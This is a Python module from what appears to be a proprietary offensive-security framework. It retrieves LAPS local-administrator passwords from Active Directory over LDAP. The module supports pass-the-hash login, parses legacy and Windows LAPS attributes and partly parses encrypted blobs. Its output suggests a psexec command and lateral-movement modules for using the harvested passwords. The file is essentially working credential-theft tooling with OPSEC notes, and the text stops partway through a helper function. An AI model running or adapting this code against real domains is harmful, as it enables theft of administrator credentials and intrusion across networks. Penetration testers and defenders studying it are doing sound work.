"""
winxploit.modules.ad.laps - LAPS Password Retrieval
=====================================================

Reads Local Administrator Password Solution (LAPS) passwords from
Active Directory via native LDAP queries.  Supports both legacy LAPS
(``ms-Mcs-AdmPwd`` attribute) and Windows LAPS
(``msLAPS-Password`` / ``msLAPS-EncryptedPassword`` attributes).

**Mechanism**:

1. Authenticate to the target Domain Controller via LDAP using ``ldap3``.
2. Enumerate computer objects that have LAPS attributes set.
3. Read the LAPS password attribute:
   - **Legacy LAPS** (``ms-Mcs-AdmPwd``): Cleartext password stored in
     a simple string attribute.  Expiry tracked in ``ms-Mcs-AdmPwdExpirationTime``.
   - **Windows LAPS** (``msLAPS-Password``): JSON structure containing
     the account name (``n``), password (``p``), and expiry timestamp (``t``).
   - **Windows LAPS Encrypted** (``msLAPS-EncryptedPassword``): Encrypted
     blob requiring decryption with DPAPI-NG (CNG Data Protection, SID-based).
     The blob consists of: Timestamp (8 bytes FILETIME) + DPAPI-NG encrypted
     buffer.  Decryption requires domain admin credentials or running on the
     DC itself.

**OPSEC Considerations**:

- LAPS password reads are standard LDAP operations.
- Only users/groups granted explicit read permissions on the LAPS
  attributes can retrieve the passwords.
- Reads are logged as Event ID 4662 (DS Access) if auditing is enabled.
- No modifications are made to Active Directory.

**Prerequisites**:

- Valid domain credentials.
- Read permissions on ``ms-Mcs-AdmPwd`` or ``msLAPS-Password`` for
  the target computer objects.
- Network access to the Domain Controller on port 389 (LDAP).

MITRE ATT&CK:
    - T1555 (Credentials from Password Stores)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
import struct
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filters
_LDAP_LAPS_LEGACY = (
    "(&(objectCategory=computer)(ms-Mcs-AdmPwd=*))"
)
_LDAP_LAPS_WINDOWS = (
    "(&(objectCategory=computer)(|(msLAPS-Password=*)(msLAPS-EncryptedPassword=*)))"
)
_LDAP_LAPS_ALL = (
    "(&(objectCategory=computer)"
    "(|(ms-Mcs-AdmPwd=*)(msLAPS-Password=*)(msLAPS-EncryptedPassword=*)))"
)

# LAPS attributes
_LEGACY_ATTRS = [
    "sAMAccountName", "dNSHostName",
    "ms-Mcs-AdmPwd", "ms-Mcs-AdmPwdExpirationTime",
]
_WINDOWS_ATTRS = [
    "sAMAccountName", "dNSHostName",
    "msLAPS-Password", "msLAPS-EncryptedPassword",
    "msLAPS-PasswordExpirationTime",
]
_ALL_ATTRS = list(set(_LEGACY_ATTRS + _WINDOWS_ATTRS))

# Windows FILETIME epoch offset (ticks between 1601-01-01 and 1970-01-01)
_FILETIME_EPOCH_OFFSET = 116444736000000000
_TICKS_PER_SECOND = 10_000_000

# DPAPI-NG blob constants
_DPAPING_BLOB_MAGIC = b"\x01\x00\x00\x00"  # Version 1
_DPAPING_NCRYPT_DESCRIPTOR_OFFSET = 36  # Offset to protection descriptor
_ENCRYPTED_LAPS_TIMESTAMP_SIZE = 8  # FILETIME is 8 bytes

# LDAP injection-safe character set for sAMAccountName values
_SAM_ACCOUNT_RE_PATTERN = r"^[a-zA-Z0-9\-_.$]+$"


class LAPSModule(BaseModule):
    """Read LAPS passwords from Active Directory for local administrator
    account access on domain-joined computers.

    Supports legacy LAPS (ms-Mcs-AdmPwd) and Windows LAPS
    (msLAPS-Password / msLAPS-EncryptedPassword).

    Typical usage::

        use ad/laps
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME helpdesk_admin
        set PASSWORD HelpDesk2024!
        set TARGET_COMPUTER WS01$
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/laps"
    description = (
        "Read LAPS passwords from AD -- legacy ms-Mcs-AdmPwd and "
        "Windows LAPS msLAPS-Password for local administrator access"
    )
    authors = [
        "Microsoft (LAPS design)",
        "Dirk-jan Mollema (LAPSDumper)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/",
        "https://github.com/n00py/LAPSDumper",
        "https://www.thehacker.recipes/ad/movement/dacl/readlapspassword",
        "https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview",
    ]
    mitre_attack = ["T1555"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "LDAP query for LAPS password attributes",
        "DS Access audit event (Event ID 4662) if enabled",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_COMPUTER",
            description="Specific computer to query (e.g. WS01$ or WS01)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LAPS_TYPE",
            description="LAPS version to query: auto (try both), legacy, or windows",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=["auto", "legacy", "windows"],
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )
        self.register_option(
            name="USE_SSL",
            description="Use LDAPS (SSL/TLS) for the LDAP connection",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check for LAPS-enabled computers with readable passwords."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        laps_type = self.get_option("LAPS_TYPE")
        ldap_port = self.get_option("LDAP_PORT")
        use_ssl = self.get_option("USE_SSL")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        laps_results = await self._enumerate_laps(
            rhost, ldap_port, domain, username, password,
            ntlm_hash, laps_type, None, use_ssl,
        )

        if laps_results:
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"Found {len(laps_results)} computer(s) with readable "
                    f"LAPS passwords"
                ),
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.7,
            details="No LAPS passwords readable (check permissions)",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Retrieve LAPS passwords from Active Directory."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_computer = self.get_option("TARGET_COMPUTER")
        laps_type = self.get_option("LAPS_TYPE")
        ldap_port = self.get_option("LDAP_PORT")
        use_ssl = self.get_option("USE_SSL")

        output_lines.append("=" * 72)
        output_lines.append("  LAPS Password Retrieval")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  Auth user:     {domain}\\{username}")
        output_lines.append(f"  LAPS type:     {laps_type}")
        if target_computer:
            output_lines.append(f"  Target:        {target_computer}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate LAPS computers via native LDAP
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Querying LAPS attributes via native LDAP ...")

            laps_results = await self._enumerate_laps(
                rhost, ldap_port, domain, username, password,
                ntlm_hash, laps_type, target_computer, use_ssl,
            )

            if not laps_results:
                return ModuleResult.failure(
                    error="No LAPS passwords found or readable",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Found {len(laps_results)} computer(s) with LAPS passwords"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Display results
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Extracting LAPS passwords ...")
            output_lines.append("")
            output_lines.append(
                f"  {'COMPUTER':<25} {'LAPS TYPE':<14} {'ADMIN ACCOUNT':<20} "
                f"{'PASSWORD':<30} {'EXPIRY'}"
            )
            output_lines.append("  " + "-" * 110)

            for entry in laps_results:
                computer = entry.get("computer", "Unknown")
                laps_entry_type = entry.get("laps_type", "Unknown")
                admin_user = entry.get("admin_account", "Administrator")
                laps_password = entry.get("password", "")
                expiry = entry.get("expiry", "N/A")

                output_lines.append(
                    f"  {computer:<25} {laps_entry_type:<14} {admin_user:<20} "
                    f"{laps_password:<30} {expiry}"
                )

                # Only create credential entries for actual recovered passwords
                if laps_password and not laps_password.startswith("<ENCRYPTED"):
                    credentials.append(CredentialInfo(
                        cred_type="plaintext",
                        domain=".",
                        username=admin_user,
                        value=laps_password,
                        source=f"LAPS ({laps_entry_type}) on {computer}",
                    ))

            output_lines.append("")

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            encrypted_count = sum(
                1 for e in laps_results
                if e.get("password", "").startswith("<ENCRYPTED")
            )
            output_lines.append("=" * 72)
            output_lines.append("  LAPS RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Computers with LAPS: {len(laps_results)}")
            output_lines.append(f"  Passwords recovered: {len(credentials)}")
            if encrypted_count:
                output_lines.append(
                    f"  Encrypted (DPAPI-NG): {encrypted_count} "
                    "(requires domain admin or DC-local decryption)"
                )
            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    Use the recovered password for local admin access via "
                "SMB, WinRM, RDP, etc."
            )
            output_lines.append(
                "    psexec.py ./Administrator:<password>@<target>"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"LAPS retrieval failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "computers_found": len(laps_results),
                "passwords_recovered": len(credentials),
                "encrypted_count": encrypted_count,
                "laps_results": laps_results,
            },
            credentials_found=credentials,
            mitre_techniques_used=["T1555"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "lateral/smbexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable.

        Uses sanitized arguments to prevent command injection.
        """
        try:
            safe_host = sanitize_command_arg(str(host))
            safe_port = sanitize_command_arg(str(port))
            cmd = (
                'powershell -NoProfile -Command '
                '"(Test-NetConnection -ComputerName '
                f"'{safe_host}' -Port {safe_port} "
                '-WarningAction SilentlyContinue).TcpTestSucceeded"'
            )
            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- LDAP connection
    # ======================================================================

    def _create_ldap_connection(
        self,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        use_ssl: bool = False,
    ) -> Any:
        """Create and return a bound ldap3 Connection.

        Supports password authentication and NTLM pass-the-hash.

        Returns:
            A bound ``ldap3.Connection`` object.

        Raises:
            ImportError: If ``ldap3`` is not installed.
            ldap3.core.exceptions.LDAPException: On connection/bind failures.
        """
        import ldap3  # type: ignore[import-untyped]

        server = ldap3.Server(
            rhost,
            port=ldap_port,
            use_ssl=use_ssl,
            get_info=ldap3.ALL,
        )

        bind_user = f"{domain}\\{username}"

        if ntlm_hash and not password:
            # NTLM pass-the-hash authentication
            normalized = self._normalize_ntlm_hash(ntlm_hash)
            lm_hash, nt_hash = normalized.split(":", 1)
            conn = ldap3.Connection(
                server,
                user=bind_user,
                password=lm_hash + ":" + nt_hash,
                authentication=ldap3.NTLM,
                auto_bind=True,
            )
        else:
            conn = ldap3.Connection(
                server,
                user=bind_user,
                password=password or "",
                authentication=ldap3.NTLM,
                auto_bind=True,
            )

        return conn

    # ======================================================================
    # Internal helpers -- LAPS enumeration (native LDAP)
    # ======================================================================

    async def _enumerate_laps(
        self,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        laps_type: str,
        target_computer: str | None,
        use_ssl: bool = False,
    ) -> list[dict[str, Any]]:
        """Query LDAP for LAPS passwords using native ldap3.

        This is the primary method. It connects directly via ldap3,
        avoiding any shell-out or external tool dependency.

        Args:
            rhost: Domain Controller IP or hostname.
            ldap_port: LDAP port number.
            domain: AD domain name (e.g. ``corp.local``).
            username: Domain username.
            password: Cleartext password (or None).
            ntlm_hash: NTLM hash for PtH (or None).
            laps_type: One of ``"auto"``, ``"legacy"``, ``"windows"``.
            target_computer: Specific computer sAMAccountName (or None for all).
            use_ssl: Whether to use LDAPS.

        Returns:
            List of dicts with keys: computer, password, laps_type,
            admin_account, expiry.
        """
        import re

        base_dn = self._domain_to_base_dn(domain)

        # Build the LDAP filter
        if target_computer:
            # Sanitize the computer name to prevent LDAP injection
            computer_name = target_computer.rstrip("$") + "$"
            # Validate sAMAccountName format
            if not re.match(_SAM_ACCOUNT_RE_PATTERN, computer_name):
                logger.warning(
                    "Invalid sAMAccountName characters in TARGET_COMPUTER: %s",
                    target_computer,
                )
                return []
            # Use LDAP escape for the filter value
            safe_name = self._ldap_escape(computer_name)
            ldap_filter = (
                f"(&(objectCategory=computer)(sAMAccountName={safe_name}))"
            )
            attrs = _ALL_ATTRS
        elif laps_type == "legacy":
            ldap_filter = _LDAP_LAPS_LEGACY
            attrs = _LEGACY_ATTRS
        elif laps_type == "windows":
            ldap_filter = _LDAP_LAPS_WINDOWS
            attrs = _WINDOWS_ATTRS
        else:  # auto
            ldap_filter = _LDAP_LAPS_ALL
            attrs = _ALL_ATTRS

        conn = None
        try:
            conn = self._create_ldap_connection(
                rhost, ldap_port, domain, username, password,
                ntlm_hash, use_ssl,
            )

            import ldap3  # type: ignore[import-untyped]
            conn.search(
                search_base=base_dn,
                search_filter=ldap_filter,
                search_scope=ldap3.SUBTREE,
                attributes=attrs,
            )

            results: list[dict[str, Any]] = []

            for entry in conn.entries:
                try:
                    parsed = self._parse_ldap_entry(entry)
                    if parsed is not None:
                        results.append(parsed)
                except Exception as entry_exc:
                    logger.debug(
                        "Failed to parse LDAP entry: %s", entry_exc,
                    )
                    continue

            return results

        except ImportError:
            logger.error(
                "ldap3 library is not installed. "
                "Install it with: pip install ldap3"
            )
            return []
        except Exception as exc:
            logger.error("LDAP query failed: %s", exc)
            return []
        finally:
            if conn is not None:
                try:
                    conn.unbind()
                except Exception:
                    pass

    def _parse_ldap_entry(self, entry: Any) -> dict[str, Any] | None:
        """Parse a single LDAP entry and extract LAPS password data.

        Handles all three LAPS types:
        - Legacy LAPS (ms-Mcs-AdmPwd)
        - Windows LAPS unencrypted (msLAPS-Password)
        - Windows LAPS encrypted (msLAPS-EncryptedPassword)

        Args:
            entry: An ldap3 Entry object from search results.

        Returns:
            Dict with computer, password, laps_type, admin_account, expiry
            or None if no LAPS data found.
        """
        computer = "Unknown"
        try:
            sam_attr = entry["sAMAccountName"]
            if sam_attr and sam_attr.value:
                computer = str(sam_attr.value).rstrip("$")
        except (KeyError, AttributeError):
            pass

        # --- Try Legacy LAPS: ms-Mcs-AdmPwd (plaintext string) ---
        try:
            legacy_pwd = entry["ms-Mcs-AdmPwd"]
            if legacy_pwd and legacy_pwd.value:
                password_str = str(legacy_pwd.value)
                expiry = "N/A"
                try:
                    expiry_attr = entry["ms-Mcs-AdmPwdExpirationTime"]
                    if expiry_attr and expiry_attr.value:
                        raw_val = expiry_attr.value
                        if isinstance(raw_val, int):
                            expiry = self._filetime_to_iso(raw_val)
                        else:
                            # Try parsing as integer string
                            expiry = self._filetime_to_iso(int(str(raw_val)))
                except (KeyError, AttributeError, ValueError, TypeError):
                    pass

                return {
                    "computer": computer,
                    "password": password_str,
                    "laps_type": "Legacy",
                    "admin_account": "Administrator",
                    "expiry": expiry,
                }
        except (KeyError, AttributeError):
            pass

        # --- Try Windows LAPS unencrypted: msLAPS-Password (JSON) ---
        try:
            win_pwd = entry["msLAPS-Password"]
            if win_pwd and win_pwd.value:
                raw_value = str(win_pwd.value)
                parsed = self._parse_windows_laps_json(raw_value)
                if parsed is not None:
                    return {
                        "computer": computer,
                        "password": parsed["password"],
                        "laps_type": "Windows",
                        "admin_account": parsed["admin_account"],
                        "expiry": parsed["expiry"],
                    }
                # JSON parsing failed -- store raw value
                logger.warning(
                    "Failed to parse msLAPS-Password JSON for %s, "
                    "storing raw value", computer,
                )
                return {
                    "computer": computer,
                    "password": raw_value,
                    "laps_type": "Windows",
                    "admin_account": "Administrator",
                    "expiry": "N/A",
                }
        except (KeyError, AttributeError):
            pass

        # --- Try Windows LAPS encrypted: msLAPS-EncryptedPassword ---
        try:
            enc_pwd = entry["msLAPS-EncryptedPassword"]
            if enc_pwd and enc_pwd.raw_values:
                encrypted_blob = enc_pwd.raw_values[0]
                if isinstance(encrypted_blob, bytes) and len(encrypted_blob) > 0:
                    decryption_result = self._handle_encrypted_laps(
                        encrypted_blob, computer,
                    )
                    return decryption_result
        except (KeyError, AttributeError):
            pass

        return None

    # ======================================================================
    # Internal helpers -- Windows LAPS JSON parsing
    # ======================================================================

    def _parse_windows_laps_json(
        self, raw_value: str,
    ) -> dict[str, str] | None:
        """Parse the Windows LAPS msLAPS-Password JSON attribute.

        Expected format::

            {"n":"Administrator","t":"2024-01-15T12:00:00Z","p":"RandomPassword123"}

        Fields:
            n - account name
            t - expiry timestamp (ISO 8601)
            p - cleartext password

        Args:
            raw_value: The raw JSON string from the LDAP attribute.

        Returns:
            Dict with password, admin_account, expiry, or None on failure.
        """
        try:
            data = json.loads(raw_value)
        except (json.JSONDecodeError, TypeError) as exc:
            logger.debug("Windows LAPS JSON decode failed: %s", exc)
            return None

        # Validate expected structure
        if not isinstance(data, dict):
            logger.debug(
                "Windows LAPS JSON is not a dict: %s", type(data).__name__,
            )
            return None

        password = data.get("p")
        if password is None:
            logger.debug("Windows LAPS JSON missing 'p' (password) field")
            return None

        if not isinstance(password, str):
            logger.debug(
                "Windows LAPS JSON 'p' field is not a string: %s",
                type(password).__name__,
            )
            return None

        admin_account = str(data.get("n", "Administrator"))
        expiry = str(data.get("t", "N/A"))

        return {
            "password": password,
            "admin_account": admin_account,
            "expiry": expiry,
        }

    # ======================================================================
    # Internal helpers -- DPAPI-NG encrypted LAPS
    # ======================================================================

    def _handle_encrypted_laps(
        self,
        encrypted_blob: bytes,
        computer: str,
    ) -> dict[str, Any]:
        """Handle an msLAPS-EncryptedPassword blob.

        The encrypted LAPS blob structure:

        +-------------------+----------------------------------------------+
        | Offset            | Field                                        |
        +-------------------+----------------------------------------------+
        | 0-7 (8 bytes)     | Timestamp (FILETIME, little-endian)          |
        | 8+                | DPAPI-NG encrypted buffer (CNG blob)         |
        +-------------------+----------------------------------------------+

        The DPAPI-NG blob uses NCrypt protection descriptors with SID-based
        encryption. Decryption typically requires:

        - Running on the Domain Controller itself, OR
        - Domain Admin credentials with access to the CNG key, OR
        - The ``cryptography`` library for local CNG DPAPI operations.

        This method parses the blob structure and attempts decryption if
        possible. If decryption is not available, it returns metadata about
        the encrypted blob.

        Args:
            encrypted_blob: Raw bytes from msLAPS-EncryptedPassword.
            computer: Computer name for logging/output.

        Returns:
            Dict with LAPS result data (may indicate encryption).
        """
        blob_info = self._parse_dpaping_blob(encrypted_blob)

        # Attempt decryption
        decrypted = self._attempt_dpaping_decrypt(
            encrypted_blob, blob_info,
        )

        if decrypted is not None:
            # Successfully decrypted -- parse the inner JSON
            parsed = self._parse_windows_laps_json(decrypted)
            if parsed is not None:
                return {
                    "computer": computer,
                    "password": parsed["password"],
                    "laps_type": "WinEncrypted",
                    "admin_account": parsed["admin_account"],
                    "expiry": parsed["expiry"],
                }
            # Decrypted but not JSON -- return raw decrypted value
            return {
                "computer": computer,
                "password": decrypted,
                "laps_type": "WinEncrypted",
                "admin_account": "Administrator",
                "expiry": blob_info.get("timestamp_iso", "N/A"),
            }

        # Could not decrypt -- return metadata
        update_ts = blob_info.get("timestamp_iso", "N/A")
        descriptor = blob_info.get("protection_descriptor", "unknown")
        blob_size = blob_info.get("blob_size", len(encrypted_blob))

        return {
            "computer": computer,
            "password": (
                f"<ENCRYPTED - DPAPI-NG, {blob_size} bytes, "
                f"descriptor={descriptor}>"
            ),
            "laps_type": "WinEncrypted",
            "admin_account": "Administrator",
            "expiry": update_ts,
        }

    def _parse_dpaping_blob(
        self,
        encrypted_blob: bytes,
    ) -> dict[str, Any]:
        """Parse the DPAPI-NG blob header to extract metadata.

        Structure of the full msLAPS-EncryptedPassword value:
        - Bytes 0-7: FILETIME timestamp (last password update)
        - Bytes 8+: DPAPI-NG encrypted buffer

        The DPAPI-NG buffer itself:
        - Bytes 0-3: Version (DWORD, expected 0x00000001)
        - Bytes 4-7: Flags (DWORD)
        - Bytes 8-11: Protection descriptor length (DWORD)
        - Bytes 12-15: Encrypted data length (DWORD)
        - Bytes 16+: Protection descriptor (UTF-16LE, null-terminated)
        - After descriptor: Encrypted content

        Args:
            encrypted_blob: Raw bytes of the full attribute value.

        Returns:
            Dict with parsed metadata (timestamp_iso, blob_size,
            protection_descriptor, dpapi_version, encrypted_data_len, etc.)
        """
        info: dict[str, Any] = {
            "blob_size": len(encrypted_blob),
            "timestamp_iso": "N/A",
            "protection_descriptor": "unknown",
            "dpapi_version": 0,
            "encrypted_data_len": 0,
            "parse_error": None,
        }

        # Parse the FILETIME timestamp (first 8 bytes)
        if len(encrypted_blob) >= _ENCRYPTED_LAPS_TIMESTAMP_SIZE:
            try:
                filetime_val = struct.unpack_from(
                    "<Q", encrypted_blob, 0,
                )[0]
                info["timestamp_iso"] = self._filetime_to_iso(filetime_val)
                info["timestamp_raw"] = filetime_val
            except struct.error as exc:
                info["parse_error"] = f"FILETIME parse error: {exc}"

        # Parse the DPAPI-NG header (bytes 8+)
        dpapi_offset = _ENCRYPTED_LAPS_TIMESTAMP_SIZE
        dpapi_data = encrypted_blob[dpapi_offset:]

        if len(dpapi_data) < 16:
            info["parse_error"] = (
                f"DPAPI-NG blob too short: {len(dpapi_data)} bytes "
                f"(minimum 16)"
            )
            return info

        try:
            # Parse DPAPI-NG header fields
            version = struct.unpack_from("<I", dpapi_data, 0)[0]
            flags = struct.unpack_from("<I", dpapi_data, 4)[0]
            descriptor_len = struct.unpack_from("<I", dpapi_data, 8)[0]
            encrypted_len = struct.unpack_from("<I", dpapi_data, 12)[0]

            info["dpapi_version"] = version
            info["dpapi_flags"] = flags
            info["descriptor_len"] = descriptor_len
            info["encrypted_data_len"] = encrypted_len

            # Extract the protection descriptor string (UTF-16LE)
            descriptor_start = 16
            if descriptor_len > 0 and len(dpapi_data) >= descriptor_start + descriptor_len:
                descriptor_bytes = dpapi_data[
                    descriptor_start:descriptor_start + descriptor_len
                ]
                try:
                    # Protection descriptor is UTF-16LE, often null-terminated
                    descriptor_str = descriptor_bytes.decode(
                        "utf-16-le",
                    ).rstrip("\x00")
                    info["protection_descriptor"] = descriptor_str
                except UnicodeDecodeError:
                    info["protection_descriptor"] = (
                        f"<binary, {descriptor_len} bytes>"
                    )

        except struct.error as exc:
            info["parse_error"] = f"DPAPI-NG header parse error: {exc}"

        return info

    def _attempt_dpaping_decrypt(
        self,
        encrypted_blob: bytes,
        blob_info: dict[str, Any],
    ) -> str | None:
        """Attempt DPAPI-NG decryption of the encrypted LAPS password.

        DPAPI-NG (CNG DPAPI) uses NCrypt protection descriptors, typically
        SID-based (e.g., ``SID=S-1-5-21-...``). Decryption requires:

        1. The process to be running in a security context that matches
           the protection descriptor (typically Domain Admins or the DC
           computer account).
        2. Access to the CNG key material stored in Active Directory
           (ms-FVE-KeyPackage and related attributes).

        This method attempts decryption using the ``cryptography`` library
        if available. In most pentest scenarios, decryption will not be
        possible without additional key material and this method will
        return None.

        Args:
            encrypted_blob: Full msLAPS-EncryptedPassword value.
            blob_info: Parsed blob metadata from ``_parse_dpaping_blob()``.

        Returns:
            Decrypted plaintext string, or None if decryption fails.
        """
        # The DPAPI-NG decryption requires the CNG root key from AD.
        # Without access to the key (stored under CN=Master Root Keys,
        # CN=Group Key Distribution Service, CN=Services in the
        # Configuration partition), we cannot decrypt.
        #
        # The full decryption process would be:
        # 1. Query AD for the Group KDS root key
        # 2. Derive the L1/L2 seed keys using the KDF
        # 3. Unwrap the CEK (Content Encryption Key) from the DPAPI-NG blob
        # 4. Decrypt the content using AES-256-GCM with the CEK
        #
        # This requires Domain Admin-level access to the Configuration
        # partition in AD, which is a separate attack step.

        try:
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM  # noqa: F401
            # The cryptography library is available, but we still need
            # the CNG root key from AD to perform decryption.
            # Log that the library is present for future use.
            logger.debug(
                "cryptography library available; DPAPI-NG decryption "
                "requires CNG root key from AD (not yet retrieved)"
            )
        except ImportError:
            logger.debug(
                "cryptography library not available; DPAPI-NG decryption "
                "not possible without it"
            )

        # Currently cannot decrypt without the root key material.
        # Return None to indicate encrypted password.
        return None

    # ======================================================================
    # Internal helpers -- fallback external tool (sanitized)
    # ======================================================================

    async def _enumerate_laps_fallback(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[dict[str, Any]]:
        """Fallback: use external lapsdumper tool with sanitized arguments.

        This is only used if native LDAP fails (e.g., ldap3 not installed).
        All arguments are sanitized via ``sanitize_command_arg()`` to prevent
        command injection.

        Args:
            session: Active session for command execution.
            rhost: Domain Controller address.
            domain: AD domain.
            username: Domain username.
            password: Cleartext password (or None).
            ntlm_hash: NTLM hash (or None).

        Returns:
            List of LAPS result dicts.
        """
        try:
            safe_domain = sanitize_command_arg(domain)
            safe_rhost = sanitize_command_arg(str(rhost))
            safe_username = sanitize_command_arg(username)

            cmd_parts = [
                "lapsdumper.py",
                "-d", f"'{safe_domain}'",
                "-l", f"'{safe_rhost}'",
                "-u", f"'{safe_username}'",
            ]

            if password:
                safe_password = sanitize_command_arg(password)
                cmd_parts.extend(["-p", f"'{safe_password}'"])
            if ntlm_hash:
                safe_hash = sanitize_command_arg(
                    self._normalize_ntlm_hash(ntlm_hash),
                )
                cmd_parts.extend(["-hashes", f"'{safe_hash}'"])

            cmd = " ".join(cmd_parts)
            stdout, stderr, rc = await self._exec(session, cmd)

            if rc == 0 and stdout.strip():
                return self._parse_lapsdumper_output(stdout)

        except ValueError as exc:
            # sanitize_command_arg raised due to injection attempt
            logger.warning(
                "Argument sanitization rejected input: %s", exc,
            )
        except Exception as exc:
            logger.debug("lapsdumper fallback failed: %s", exc)

        return []

    def _parse_lapsdumper_output(
        self, output: str,
    ) -> list[dict[str, Any]]:
        """Parse LAPSDumper tool output with strict validation.

        Expected format per line: ``COMPUTER$   PASSWORD``

        Lines starting with ``[``, ``-``, or that are empty are skipped.

        Args:
            output: Raw stdout from lapsdumper.

        Returns:
            List of LAPS result dicts.
        """
        results: list[dict[str, Any]] = []

        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("[") or line.startswith("-"):
                continue

            # Typical format: COMPUTER$   PASSWORD
            parts = line.split()
            if len(parts) < 2:
                continue

            computer = parts[0].rstrip("$")
            laps_password = parts[-1]

            # Basic validation -- skip lines that don't look like results
            if not computer or not laps_password:
                continue
            # Computer names should be alphanumeric + hyphens
            import re
            if not re.match(r"^[a-zA-Z0-9\-_.]+$", computer):
                continue

            results.append({
                "computer": computer,
                "password": laps_password,
                "laps_type": "auto",
                "admin_account": "Administrator",
                "expiry": "N/A",
            })

        return results

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))

    @staticmethod
    def _filetime_to_iso(filetime: int) -> str:
        """Convert Windows FILETIME to ISO 8601 timestamp string.

